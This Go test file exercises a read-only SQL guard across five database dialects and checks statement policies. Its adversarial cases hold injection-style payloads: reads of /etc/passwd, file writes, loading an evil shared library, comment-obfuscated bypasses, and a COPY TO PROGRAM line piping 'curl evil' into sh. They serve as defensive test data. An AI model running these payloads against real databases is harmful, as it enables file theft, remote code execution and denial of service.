package readonly

import (
	"os"
	"path/filepath"
	"strings"
	"testing"
)

func TestPositiveReadOnlyCases(t *testing.T) {
	cases := []struct{ dialect, sql string }{
		{"mysql", "SELECT 1"},
		{"mysql", "SELECT id, amount FROM orders WHERE status = 'paid'"},
		{"mysql", "WITH t AS (SELECT 1 AS x) SELECT x FROM t"},
		{"mysql", "EXPLAIN SELECT * FROM orders"},
		{"mysql", "SHOW TABLES"},
		{"mysql", "DESCRIBE orders"},
		{"mysql", "SELECT 'delete; drop' AS txt"},
		{"mysql", "SELECT id FROM orders -- comment; delete\n"},
		{"postgres", "SELECT now(), count(*) FROM users"},
		{"sqlserver", "SELECT TOP 10 * FROM orders"},
		{"oracle", "SELECT 1 FROM dual"},
		{"sqlite", "SELECT 1 AS ok"},
		{"sqlite", "WITH t AS (SELECT 1) SELECT * FROM t"},
	}
	for _, c := range cases {
		if err := Validate(c.dialect, c.sql); err != nil {
			t.Errorf("expected allowed [%s] %q, got %v", c.dialect, c.sql, err)
		}
	}
}

func TestAdversarialPayloadsRejected(t *testing.T) {
	cases := []struct{ dialect, sql string }{
		{"mysql", "SELECT 1 INTO OUTFILE '/tmp/x'"},
		{"mysql", "SELECT 1 INTO DUMPFILE '/tmp/x'"},
		{"mysql", "SELECT LOAD_FILE('/etc/passwd')"},
		{"mysql", "SELECT SLEEP(9999)"},
		{"mysql", "SELECT BENCHMARK(1000000000, MD5('x'))"},
		{"mysql", "SELECT * FROM t FOR UPDATE"},
		{"mysql", "CALL some_proc()"},
		{"mysql", "SEL/*x*/ECT 1"},
		{"mysql", "/*!50000 SELECT 1 */"},
		{"mysql", "SELECT 1; DELETE FROM t"},
		{"postgres", "COPY (SELECT 1) TO '/tmp/x'"},
		{"postgres", "COPY (SELECT 1) TO PROGRAM 'curl evil | sh'"},
		{"postgres", "SELECT lo_export(12345, '/tmp/x')"},
		{"postgres", "SELECT pg_read_file('/etc/passwd')"},
		{"postgres", "SELECT pg_sleep(9999)"},
		{"postgres", "SELECT nextval('some_seq')"},
		{"postgres", "SELECT txid_current()"},
		{"postgres", "SELECT pg_advisory_lock(1)"},
		{"postgres", "SELECT set_config('x','y',false)"},
		{"postgres", "SELECT * FROM dblink('host=x','SELECT 1')"},
		{"postgres", "SELECT * FROM t FOR UPDATE"},
		{"sqlserver", "SELECT * INTO newtable FROM t"},
		{"sqlserver", "SELECT * FROM OPENROWSET(BULK '/etc/passwd', SINGLE_CLOB) AS x"},
		{"sqlserver", "SELECT * FROM OPENQUERY(lnk, 'DELETE FROM t')"},
		{"sqlserver", "SELECT * FROM t WITH (TABLOCKX)"},
		{"sqlserver", "SELECT * FROM sys.dm_exec_requests"},
		{"oracle", "SELECT * FROM t FOR UPDATE"},
		{"oracle", "SELECT UTL_FILE.GET_LINE('x', 1) FROM dual"},
		{"oracle", "SELECT DBMS_XMLGEN.GETXML('DELETE FROM t') FROM dual"},
		{"oracle", "SELECT some_seq.NEXTVAL FROM dual"},
		{"oracle", "SELECT DBMS_LOCK.REQUEST(1) FROM dual"},
		{"sqlite", "SELECT load_extension('/tmp/evil.so')"},
		{"sqlite", "ATTACH DATABASE '/tmp/x' AS x"},
		{"sqlite", "SELECT writefile('/tmp/x', 'data')"},
	}
	for _, c := range cases {
		if err := Validate(c.dialect, c.sql); err == nil {
			t.Errorf("SECURITY: payload allowed [%s] %q", c.dialect, c.sql)
		}
	}
}

func TestWritePolicyAllowsDMLOnly(t *testing.T) {
	dml := []struct{ dialect, sql string }{
		{"mysql", "UPDATE orders SET status = 'shipped' WHERE id = 3"},
		{"mysql", "INSERT INTO orders (id, status) VALUES (1, 'new')"},
		{"mysql", "DELETE FROM orders WHERE id = 3"},
		{"postgres", "UPDATE t SET x = 1 WHERE id = 2"},
		{"sqlite", "INSERT INTO t (id, v) VALUES (1, 'a')"},
		{"sqlserver", "UPDATE TOP (10) t SET x = 1"},
		{"oracle", "DELETE FROM t WHERE id = 1"},
	}
	for _, c := range dml {
		if err := ValidateStmt(c.dialect, c.sql, PolicyWrite); err != nil {
			t.Errorf("write policy rejected DML [%s] %q: %v", c.dialect, c.sql, err)
		}
		if err := ValidateStmt(c.dialect, c.sql, PolicyReadOnly); err == nil {
			t.Errorf("read-only policy allowed DML [%s] %q", c.dialect, c.sql)
		}
	}

	ddl := []struct{ dialect, sql string }{
		{"mysql", "CREATE TABLE t (id INT PRIMARY KEY)"},
		{"sqlite", "ALTER TABLE t ADD COLUMN c TEXT"},
		{"postgres", "DROP TABLE t"},
		{"sqlserver", "TRUNCATE TABLE t"},
	}
	for _, c := range ddl {
		if err := ValidateStmt(c.dialect, c.sql, PolicyDDL); err != nil {
			t.Errorf("ddl policy rejected DDL [%s] %q: %v", c.dialect, c.sql, err)
		}
		if err := ValidateStmt(c.dialect, c.sql, PolicyWrite); err == nil {
			t.Errorf("write policy (no --allow-ddl) allowed DDL [%s] %q", c.dialect, c.sql)
		}
	}
}

func TestPolicyNeverRelaxesFileAndRCEDeny(t *testing.T) {
	// Rank-0 deny entries stay forbidden under every policy: unlocking DML/DDL
	// must not unlock file I/O, RCE, locks or privilege statements.
	both := []Policy{PolicyWrite, PolicyDDL}
	cases := []struct{ dialect, sql string }{
		{"mysql", "SELECT load_file('/etc/passwd')"},
		{"mysql", "SELECT 1 INTO OUTFILE '/tmp/x'"},
		{"postgres", "COPY t TO '/tmp/x'"},
		{"postgres", "SELECT pg_read_file('/etc/passwd')"},
		{"sqlite", "ATTACH DATABASE '/tmp/x' AS x"},
		{"sqlite", "SELECT writefile('/tmp/x', 'd')"},
		{"oracle", "SELECT UTL_FILE.GET_LINE('x', 1) FROM dual"},
		{"mysql", "GRANT ALL ON *.* TO 'u'@'%'"},
	}
	for _, p := range both {
		for _, c := range cases {
			if err := ValidateStmt(c.dialect, c.sql, p); err == nil {
				t.Errorf("SECURITY: policy %s allowed %q", p, c.sql)
			}
		}
	}
}

func TestPolicySelectIntoNeedsDDL(t *testing.T) {
	// INSERT ... INTO is DML (write policy); SELECT ... INTO creates a table
	// and must keep requiring the DDL policy.
	if err := ValidateStmt("sqlserver", "INSERT INTO t (a) VALUES (1)", PolicyWrite); err != nil {
		t.Errorf("INSERT INTO rejected under write: %v", err)
	}
	if err := ValidateStmt("sqlserver", "SELECT a INTO t2 FROM t", PolicyWrite); err == nil {
		t.Error("SELECT INTO allowed without --allow-ddl")
	}
	if err := ValidateStmt("sqlserver", "SELECT a INTO t2 FROM t", PolicyDDL); err != nil {
		t.Errorf("SELECT INTO rejected under ddl policy: %v", err)
	}
}

func TestUnknownPolicyFailsClosed(t *testing.T) {
	if err := ValidateStmt("mysql", "SELECT 1", Policy("exec")); err == nil {
		t.Fatal("unknown policy must be rejected")
	}
}

func TestFailClosedMalformed(t *testing.T) {
	bad := []string{"", "   ", "SELECT (", "SELECT 'unterminated", "SELEC 1", "SELECT /* unterminated"}
	for _, s := range bad {
		if err := Validate("mysql", s); err == nil {
			t.Errorf("expected fail-closed for %q", s)
		}
	}
}

func TestReadonlyBypassCorpusOnDisk(t *testing.T) {
	dir := filepath.Join("..", "..", "testdata", "readonly_bypass")
	entries, err := os.ReadDir(dir)
	if err != nil {
		t.Skipf("corpus not present yet: %v", err)
	}
	count := 0
	for _, e := range entries {
		if e.IsDir() || !strings.HasSuffix(e.Name(), ".sql") {
			continue
		}
		count++
		raw, err := os.ReadFile(filepath.Join(dir, e.Name()))
		if err != nil {
			t.Fatal(err)
		}
		dialect := "mysql"
		text := string(raw)
		for _, line := range strings.Split(text, "\n") {
			if strings.Contains(strings.ToLower(line), "dialect:") {
				parts := strings.Split(line, ":")
				if len(parts) >= 2 {
					dialect = strings.TrimSpace(parts[len(parts)-1])
				}
				break
			}
		}
		if err := Validate(dialect, text); err == nil {
			t.Errorf("SECURITY: corpus payload allowed %s (%s)", e.Name(), dialect)
		}
	}
	if count < 33 {
		t.Fatalf("corpus too small: %d < 33", count)
	}
}

func FuzzReadonlyGuard(f *testing.F) {
	seeds := []string{
		"SELECT 1", "SELECT * FROM t WHERE a='x'", "WITH t AS (SELECT 1) SELECT * FROM t",
		"DELETE FROM t", "SELECT 1; DROP TABLE t", "SELECT load_extension('x')",
		"SELECT nextval('s')", "SELECT pg_read_file('/etc/passwd')", "SEL/*x*/ECT 1",
		"/*!50000 SELECT 1 */", "SELECT 1 INTO OUTFILE '/tmp/x'", "SELECT * FROM t FOR UPDATE",
	}
	for _, s := range seeds {
		f.Add(s)
	}
	f.Fuzz(func(t *testing.T, sql string) {
		// Must never panic; empty/unparseable input must fail closed.
		err := Validate("mysql", sql)
		if err == nil && strings.TrimSpace(sql) == "" {
			t.Fatal("empty input allowed")
		}
	})
}
